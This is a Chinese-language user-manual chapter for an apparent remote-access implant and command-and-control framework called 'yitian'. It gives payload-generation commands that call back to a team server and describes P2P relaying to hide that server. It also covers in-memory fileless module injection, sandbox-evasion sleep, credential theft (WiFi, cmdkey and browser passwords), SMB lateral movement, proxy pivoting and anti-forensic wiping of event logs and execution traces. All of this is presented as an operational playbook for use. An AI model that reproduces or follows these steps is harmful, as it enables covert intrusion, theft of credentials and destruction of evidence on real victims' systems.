> 所属：[完整使用手册](../manual.md) · 章节：进阶用法（混传、P2P、能力包、休眠、横向、反取证、保活）

# 第四部分 · 进阶用法

## 4.1 传输混用：同一台机器两份载荷

只用 tcp，网络一抖就掉线；只用 http，响应慢。

做法：同一台机器投两份载荷，传输不同、名字不同。

```powershell
python -m yitian.server.cli gen --host 1.2.3.4 --transport tcp  --mode session --name yj_t
python -m yitian.server.cli gen --host 1.2.3.4 --transport http --mode beacon --sleep 30 --jitter 40 --name yj_h
```

两份载荷的 `build_id` 不同，是两个独立会话，互不干扰。

- 主用 `tcp` 那条：实时操作、跳板、传文件
- `http` 那条当备份：tcp 断了它还在，30 秒后自己回来

同一份载荷投到多台机器上也没问题。1.0.1 起握手层带了 `host_uid`
（Windows 从 `MachineGuid` + 用户 SID、Linux 从 `/etc/machine-id`、
Android 从 `ANDROID_ID` 派生），服务端按它区分主机，
同一出口 IP 后面的几台机器各占一条会话，不会互相顶 `channel`；
TCP / HTTP / DNS 三条传输都生效。

一个传输一份载荷这条仍然成立：同一台机器上 tcp 和 http 两份载荷
`build_id` 不同，本来就是两个会话，不会串。

1.0.0 及更早的载荷没有 `host_uid`，同 NAT 多机仍会互顶。要修复效果
得重新生成载荷，见 [CHANGELOG.md](../../CHANGELOG.md) 的升级说明。

## 4.2 P2P 中继：不暴露的服务端

team server 的公网 IP 一旦被标记，所有载荷全废。

做法：只让一台载荷直连 team server，其它载荷连它。

```powershell
# 父节点：带 relay 端口
python -m yitian.server.cli gen --host 1.2.3.4 --relay-port 9101 --name yj_parent
```

父节点上线后，服务端会记录它可作为中继。子节点生成时指定父节点：

```powershell
python -m yitian.server.cli gen --host 10.0.0.5 --port 9101 --name yj_child
```

子节点连的是父节点的内网 IP `10.0.0.5:9101`，不碰公网 team server。

效果：
- team server 只看到一个出口 IP
- 子节点和父节点之间是内网流量，不触发出网告警
- 父节点掉线，子节点自动重连到父节点的新地址（如果配了的话）

会话列表里子节点标 `relay`，`parent_id` 指向父节点。

## 4.3 能力包按需注入

常驻样本体积越小越安全，但核心命令又不能砍。

做法：基础命令编进壳里，扩展能力做成包，上线后按需注入。

```powershell
# 构建基础版（153 KB，94 条内置命令够用）
python -m yitian.server.cli gen --host 1.2.3.4 --lang cs --name yj_slim

# 上线后按需注入
python -m yitian.server.cli extend <会话ID> net -w      # 现在能 portscan 了
python -m yitian.server.cli extend <会话ID> cred -w     # 现在能抓 WiFi 密码了
python -m yitian.server.cli extend <会话ID> collect -w  # 现在能跑 collect 了

# 干完活卸掉，内存回收
```

原理：能力包是 lzma 压缩的 Python 源码，随任务下发，
植入体在内存里 `lzma.decompress` → `compile` → `exec` → 读 `COMMANDS` 表注册命令。
全程不落盘，磁盘上找不到特征。

`unload` 之后命令从 `Executor.__dict__` 里摘掉，内存也还回去。

## 4.4 反沙箱长休眠

样本被扔进自动沙箱，5 分钟出报告，报告写「无恶意行为」。

做法：勾「命中后长休眠」。

逻辑：启动时检查调试器/虚拟机/沙箱账号/分析工具/可疑父进程/计时加速。
命中则静默挂 6~7 小时（每分钟复查一次，分析工具一关立刻放行）。

- 沙箱报告超时（通常 3~10 分钟），样本被判「无行为」
- 真实机器上用户不会开 IDA 挂调试器，几乎不会命中
- 万一命中（比如用户装了抓包工具），工具一关就放行，不会永久沉默

休眠发生在自动隐藏/自启之前，休眠期间不会建立持久化：
如果机器中途关机，样本就没了。这是刻意的，没确认安全就不落盘。

## 4.5 从一台机器到整个域

按这个顺序走：

```
① 上线（tcp session）
   ↓
② sysinfo + ps
   ↓ 判断：是不是管理员？有没有域？
③ 提权（若需要）
   shell cmd="whoami /priv"     看 SeDebugPrivilege 等
   ↓
④ 摸清环境
   extend <sid> net -w           内网有什么
   extend <sid> cred -w          有没有存着的凭据
   extend <sid> av -w            什么杀软、排除项开了没
   ↓
⑤ 情报收集（落盘成 JSON，方便后续分析）
   collect <sid> -s all
   ↓
⑥ 横向
   spread mode=lan               先扫，看有哪些活机器
   spread mode=smb host=10.0.0.5 user=admin pass=xxx
   ↓
⑦ 子节点上线（relay 传输）
   ↓
⑧ 跳板进内网
   钉住子节点 → 浏览器走 127.0.0.1:1080
```

判断点：

- 第 ③ 步不是必做。`whoami /priv` 显示已是 `High Mandatory Level` 就不用提
- 第 ④ 步的 `cred` 包最容易出成果：WiFi 密码、cmdkey 存的口令、浏览器保存的密码
- 第 ⑥ 步的 `spread smb` 需要已有凭据。没凭据就先做 ④
- 第 ⑦ 步的子节点用 `relay` 传输，不直接连 team server

## 4.6 反取证的时机

不要一上线就清痕迹，清了之后自己也没法回溯。

| 时机 | 做什么 |
|---|---|
| 上线初期 | 什么都不清。先把 `collect` 跑完，把需要的东西拿到手 |
| 操作中 | 正常操作。反取证看护线程会自动清 Prefetch 等易再生痕迹 |
| 收尾 | `selfdestruct`。它会先跑一遍完整反取证，再拆驻留删自身 |

`selfdestruct` 内部顺序：

```
反取证（Amcache/ShimCache/PSReadline/Prefetch/UserAssist/最近文档/事件日志）
   ↓
拆持久化（按 ~/.yj_persist.json 逐条精确回滚）
   ↓
删自身 + 所有隐藏副本
   ↓
退出
```

先删自身再清痕迹的话，痕迹清理的代码已经不在内存里了。顺序不能反。

## 4.7 会话保活与超时判定

服务端每 30 秒巡检一次，`http`/`https`/`dns` 会话超过 180 秒没心跳就判死下线。

- beacon 的 `sleep` 不要超过 150 秒，否则会被误判下线
  （`sleep=120 jitter=20` 是安全上限）
- `tcp` 会话不受此限制（长连接断开立即感知）
- 判死只是标记 `alive=0` 并记日志，不会删数据库记录，
  会话历史还在，重新上线后 `last_seen` 会更新

---

